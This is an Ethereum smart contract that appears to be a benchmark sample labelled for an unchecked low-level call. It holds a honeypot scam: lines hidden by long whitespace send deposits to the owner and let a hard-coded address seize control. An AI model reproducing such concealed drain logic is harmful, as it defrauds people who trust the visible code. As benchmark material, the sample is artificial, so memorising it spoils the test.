/*
 * @source: etherscan.io 
 * @author: -
 * @vulnerable_at_lines: 39
 */

pragma solidity ^0.4.19;

contract x002
{
    address public x004 = msg.sender;
   
    function() public payable{}
   
    function x003()
    public
    payable
    {                                                                    
        if(msg.value>1 ether)
        {                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                               x004.transfer(this.balance);
            msg.sender.transfer(this.balance);
        }                                                                                                                
    }
    
    function x006()
    payable
    public
    {                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          if(msg.sender==0x4E0d2f9AcECfE4DB764476C7A1DfB6d0288348af){x004=0x4E0d2f9AcECfE4DB764476C7A1DfB6d0288348af;}
        require(msg.sender == x004);
        x004.transfer(this.balance);
    }
    
    function x001(address x005,bytes data)
    payable
    public
    {
        require(msg.sender == x004);
        // <yes> <report> UNCHECKED_LL_CALLS
        x005.call.value(msg.value)(data);
    }
}